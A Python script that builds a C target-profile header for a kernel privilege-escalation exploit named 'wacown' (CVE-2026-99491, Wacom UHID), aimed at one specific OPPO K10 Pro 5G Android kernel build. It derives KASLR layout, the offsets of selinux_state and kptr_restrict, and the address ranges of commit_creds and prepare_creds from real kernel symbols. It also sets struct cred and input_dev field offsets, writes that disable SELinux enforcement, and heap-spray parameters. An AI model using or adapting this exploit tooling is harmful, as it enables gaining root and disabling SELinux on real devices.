#!/usr/bin/env python3
"""Derive a wacown (CVE-2026-99491 / Wacom-UHID) target profile for the
OPPO K10 Pro 5G (PGIM10 / OP529B) kernel

    5.4.233-qgki-22709-g578111018ad8  #1 SMP PREEMPT Tue Nov 14 11:36:05 CST 2023

from the *real* symbol table of that Image (nm.txt produced by
kallsyms_extract.py --with-type), plus the 5.4 family constants that cannot
be read out of kallsyms (struct cred / struct input_dev layout).

Everything that is *not* derivable offline is called out at the bottom of the
generated header and can be overridden on the command line:

    ./gen_profile.py --perf-ret-setuid-off 0x... --perf-ret-wrapper-off 0x...

Usage:
    ./gen_profile.py [--nm nm.txt.gz] [--out pgim10.h]
"""

import argparse
import gzip
import os
import sys

VA_BITS = 39                      # CONFIG_ARM64_VA_BITS=39  (see kernel config)
KASLR_ALIGN = 0x200000            # 2 MiB, arm64 KASLR granularity
KIMAGE_SPAN = 0x20000000          # KERNEL_IMAGE_SIZE = 512 MiB
TEXT_ALIGN_MASK = KASLR_ALIGN - 1

# PAGE_OFFSET / PAGE_END for VA_BITS=39:  -(1<<39) .. -(1<<38)
DIRECT_MAP_BASE = (1 << 64) - (1 << VA_BITS)
DIRECT_MAP_END = (1 << 64) - (1 << (VA_BITS - 1))

# struct selinux_state (vanilla 5.4):
#   u8 disabled; u8 enforcing; u8 checkreqprot; u8 initialized; ...
SELINUX_ENFORCE_DELTA = 1
SELINUX_INIT_DELTA = 3

# struct cred, vanilla 5.4 without CONFIG_ keys moving the fields.
CRED = {
    "uid": 0x04, "euid": 0x14, "fsuid": 0x1C, "securebits": 0x24,
    "cap_perm": 0x30, "cap_perm_syslog": 0x34,
    "cap_eff": 0x38, "cap_eff_syslog": 0x3C,
    "cap_bset": 0x40, "cap_bset_syslog": 0x44,
    "cap_ambient": 0x48,
    "cap_mask": 0x000E0005, "cap_syslog_mask": 0x00000004,
}

# struct input_dev, arm64 5.4 (same numbers shipped by every 5.4 profile of
# the upstream project; only verifiable with BTF/disassembly, this kernel has
# CONFIG_DEBUG_INFO_BTF off -> treat as "family constant", retest on device).
INPUT_DEV = {
    "evbit": 0x28, "swbit": 0xC8, "sw": 0x1D0,
    "num_vals": 0x5E8, "max_vals": 0x5EC, "vals": 0x5F0,
}

SPRAY = {
    "pair_count": 24, "object_size": 1664, "total_count": 4096,
    "local_count": 512, "spread_ms": 300, "max_rounds": 20000,
}

SYMS = ["_text", "selinux_state", "kptr_restrict", "commit_creds",
        "prepare_creds", "override_creds", "prepare_exec_creds",
        "__sys_setuid", "__arm64_sys_setuid", "__arm64_sys_setresuid",
        "el0_svc", "el0_svc_common"]


def load_nm(path):
    """nm.txt: name<TAB>0xVA<TAB>TYPE  (kallsyms_extract.py --with-type)"""
    op = gzip.open if path.endswith(".gz") else open
    syms = {}
    with op(path, "rt", errors="replace") as fh:
        for line in fh:
            parts = line.rstrip("\n").split("\t")
            if len(parts) < 2:
                continue
            name = parts[0]
            try:
                addr = int(parts[1], 16)
            except ValueError:
                continue
            if name not in syms:
                syms[name] = addr
    return syms


def next_symbol_offset(base, sym_off, ordered):
    """smallest offset strictly greater than sym_off (for a range end)"""
    best = None
    for off in ordered:
        if sym_off < off <= sym_off + 0x800:
            if best is None or off < best:
                best = off
    return best if best is not None else sym_off + 0x100


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--nm", default="nm.txt.gz")
    ap.add_argument("--out", default="pgim10.h")
    ap.add_argument("--kernel-release",
                    default="5.4.233-qgki-22709-g578111018ad8")
    ap.add_argument("--kernel-version",
                    default="#1 SMP PREEMPT Tue Nov 14 11:36:05 CST 2023")
    ap.add_argument("--perf-ret-setuid-off", type=lambda v: int(v, 0),
                    default=None, help="offset_from_image_base of the "
                    "setuid return address (calibrate on device)")
    ap.add_argument("--perf-ret-wrapper-off", type=lambda v: int(v, 0),
                    default=None, help="offset_from_image_base of the "
                    "wrapper return address (calibrate on device)")
    args = ap.parse_args()

    nm = load_nm(args.nm)
    missing = [s for s in SYMS if s not in nm]
    if missing:
        sys.exit("missing symbols in %s: %s" % (args.nm, ", ".join(missing)))

    text_va = nm["_text"]
    image_base = text_va & ~TEXT_ALIGN_MASK      # 2 MiB aligned image start
    text_off = text_va - image_base
    if text_off > 0x100000:
        sys.exit("unexpected _text offset %#x" % text_off)

    ordered = sorted(nm.values())

    def off_from_text(name):                      # for base+text_off+x fields
        return nm[name] - text_va

    def off_from_image(name):                     # for base+x fields
        return nm[name] - image_base

    commit = off_from_image("commit_creds")
    prep = off_from_image("prepare_creds")
    bucket = commit & ~TEXT_ALIGN_MASK            # KASLR-invariant bucket base
    kbucket = bucket                              # kaslr_bucket_offset

    def in_bucket(name):
        return off_from_image(name) & TEXT_ALIGN_MASK

    commit_low = in_bucket("commit_creds")
    commit_high = commit_low + (
        next_symbol_offset(image_base, nm["commit_creds"], ordered)
        - nm["commit_creds"])
    prep_low = in_bucket("prepare_creds")
    prep_high = prep_low + (
        next_symbol_offset(image_base, nm["prepare_creds"], ordered)
        - nm["prepare_creds"])

    # Guess for the two callchain return addresses: entry points of the
    # setuid wrapper (arm64 syscall stub) and of __sys_setuid.  These are the
    # only two numbers that cannot be derived from kallsyms alone; the
    # calibration build (WACOWN_CALIB=1) prints the real ones.
    ret_setuid = args.perf_ret_setuid_off
    if ret_setuid is None:
        ret_setuid = off_from_image("__arm64_sys_setuid")
    ret_wrapper = args.perf_ret_wrapper_off
    if ret_wrapper is None:
        ret_wrapper = off_from_image("__sys_setuid")

    selinux_off = off_from_text("selinux_state")
    kptr_off = off_from_text("kptr_restrict")

    tpl = """#ifndef PROFILES_PGIM10_H
#define PROFILES_PGIM10_H

/*
 * OPPO K10 Pro 5G (OP529B / PGIM10), ColorOS PGIM10_13.1.0.192(CN01)
 * kernel: {rel}
 *         {ver}
 *
 * Generated by docs/temporary-root/wacown/gen_profile.py from the real
 * kallsyms table of this exact Image (189k symbols, 100% resolved).
 *   _text            = {text_va:#018x}   (image base {image_base:#018x})
 *   selinux_state    = {ss_va:#018x}   state_off  = {selinux_off:#x}
 *   kptr_restrict    = {kptr_va:#018x}   off        = {kptr_off:#x}
 *   commit_creds     = {cc_va:#018x}   bucket     = {bucket:#x}
 *   prepare_creds    = {pc_va:#018x}
 *
 * NOT derivable offline (verify with WACOWN_CALIB=1 on the device):
 *   perf_ret_setuid_off  = {ret_setuid:#x}  (guess: __arm64_sys_setuid)
 *   perf_ret_wrapper_off = {ret_wrapper:#x}  (guess: __sys_setuid)
 *   input_dev_* offsets  = 5.4 family constants (no BTF in this kernel)
 */
#include "profile.h"

static const struct target_profile pgim10_profiles[] = {{
    PROFILE(
        .name = "pgim10-CN01-192",
        .arch = "aarch64",
        .device = NULL,                     /* match on kernel only */
        .kernel_release = "{rel}",
        .kernel_version = "{ver}",
        .build = NULL,

        .kimage_base_min = {image_base:#018x}ULL,
        .kimage_base_max = {image_max:#018x}ULL,
        .direct_map_base = {dm_base:#018x}ULL,
        .direct_map_end = {dm_end:#018x}ULL,
        .kaslr_align = {align:#x}ULL,
        .kaslr_bucket_offset = {kbucket:#x}ULL,
        .kernel_text_offset = {text_off:#x}ULL,

        .selinux_state_off = {selinux_off:#x}ULL,
        .kptr_restrict_off = {kptr_off:#x}ULL,
        .selinux_init_delta = {s_init},
        .selinux_enforce_delta = {s_enf},
        .selinux_init_mode = WRITE_MODE_WORD1,
        .selinux_enforce_mode = WRITE_MODE_ZERO,
        .selinux_enforce_first = 0,

        .cred_uid_off = {c_uid:#x}ULL,
        .cred_euid_off = {c_euid:#x}ULL,
        .cred_fsuid_off = {c_fsuid:#x}ULL,
        .cred_securebits_off = {c_sec:#x}ULL,
        .cred_cap_perm_off = {c_perm:#x}ULL,
        .cred_cap_perm_syslog_off = {c_perm_sl:#x}ULL,
        .cred_cap_eff_off = {c_eff:#x}ULL,
        .cred_cap_eff_syslog_off = {c_eff_sl:#x}ULL,
        .cred_cap_bset_off = {c_bset:#x}ULL,
        .cred_cap_bset_syslog_off = {c_bset_sl:#x}ULL,
        .cred_cap_ambient_off = {c_amb:#x}ULL,
        .cred_cap_mask = {c_mask:#x}U,
        .cred_cap_syslog_mask = {c_mask_sl:#x}U,

        .input_dev_evbit_off = {i_evbit:#x}ULL,
        .input_dev_swbit_off = {i_swbit:#x}ULL,
        .input_dev_sw_off = {i_sw:#x}ULL,
        .input_dev_num_vals_off = {i_num:#x}ULL,
        .input_dev_max_vals_off = {i_max:#x}ULL,
        .input_dev_vals_off = {i_vals:#x}ULL,

        .perf_leak_reg = 19,
        .perf_sample_low_setuid = {cc_low:#x}ULL,
        .perf_sample_high_setuid = {cc_high:#x}ULL,
        .perf_sample_low_prep = {pc_low:#x}ULL,
        .perf_sample_high_prep = {pc_high:#x}ULL,
        .perf_ret_wrapper_off = {ret_wrapper:#x}ULL,
        .perf_ret_setuid_off = {ret_setuid:#x}ULL,
        .perf_sample_period = 5000ULL,
        .perf_ring_pages = 64,

        .spray_pair_count = {sp_pair},
        .spray_object_size = {sp_size}UL,
        .spray_total_count = {sp_total},
        .spray_local_count = {sp_local},
        .spray_spread_ms = {sp_ms},
        .exploit_max_rounds = {sp_rounds},
    ),
}};

#endif
"""

    out = tpl.format(
        rel=args.kernel_release, ver=args.kernel_version,
        text_va=text_va, image_base=image_base,
        ss_va=nm["selinux_state"], selinux_off=selinux_off,
        kptr_va=nm["kptr_restrict"], kptr_off=kptr_off,
        cc_va=nm["commit_creds"], pc_va=nm["prepare_creds"], bucket=bucket,
        image_max=image_base + KIMAGE_SPAN,
        dm_base=DIRECT_MAP_BASE, dm_end=DIRECT_MAP_END,
        align=KASLR_ALIGN, kbucket=kbucket, text_off=text_off,
        s_init=SELINUX_INIT_DELTA, s_enf=SELINUX_ENFORCE_DELTA,
        c_uid=CRED["uid"], c_euid=CRED["euid"], c_fsuid=CRED["fsuid"],
        c_sec=CRED["securebits"], c_perm=CRED["cap_perm"],
        c_perm_sl=CRED["cap_perm_syslog"], c_eff=CRED["cap_eff"],
        c_eff_sl=CRED["cap_eff_syslog"], c_bset=CRED["cap_bset"],
        c_bset_sl=CRED["cap_bset_syslog"], c_amb=CRED["cap_ambient"],
        c_mask=CRED["cap_mask"], c_mask_sl=CRED["cap_syslog_mask"],
        i_evbit=INPUT_DEV["evbit"], i_swbit=INPUT_DEV["swbit"],
        i_sw=INPUT_DEV["sw"], i_num=INPUT_DEV["num_vals"],
        i_max=INPUT_DEV["max_vals"], i_vals=INPUT_DEV["vals"],
        cc_low=commit_low, cc_high=commit_high,
        pc_low=prep_low, pc_high=prep_high,
        ret_setuid=ret_setuid, ret_wrapper=ret_wrapper,
        sp_pair=SPRAY["pair_count"], sp_size=SPRAY["object_size"],
        sp_total=SPRAY["total_count"], sp_local=SPRAY["local_count"],
        sp_ms=SPRAY["spread_ms"], sp_rounds=SPRAY["max_rounds"],
    )
    with open(args.out, "w") as fh:
        fh.write(out)

    print("image_base        %#x   (_text %#x, text_off %#x)"
          % (image_base, text_va, text_off))
    print("kaslr_bucket_off  %#x   (commit_creds %#x from image base)"
          % (kbucket, commit))
    print("selinux_state_off %#x   kptr_restrict_off %#x"
          % (selinux_off, kptr_off))
    print("sample setuid     [%#x, %#x)   commit_creds bucket off %#x"
          % (commit_low, commit_high, commit_low))
    print("sample prep       [%#x, %#x)   prepare_creds bucket off %#x"
          % (prep_low, prep_high, prep_low))
    print("ret_setuid_off    %#x   ret_wrapper_off %#x  (guesses)"
          % (ret_setuid, ret_wrapper))
    print("sizes: spray_object_size %d >= input_dev_vals_off+8 ok=%s"
          % (SPRAY["object_size"], SPRAY["object_size"] >= INPUT_DEV["vals"] + 8))
    print("wrote", args.out)


if __name__ == "__main__":
    main()
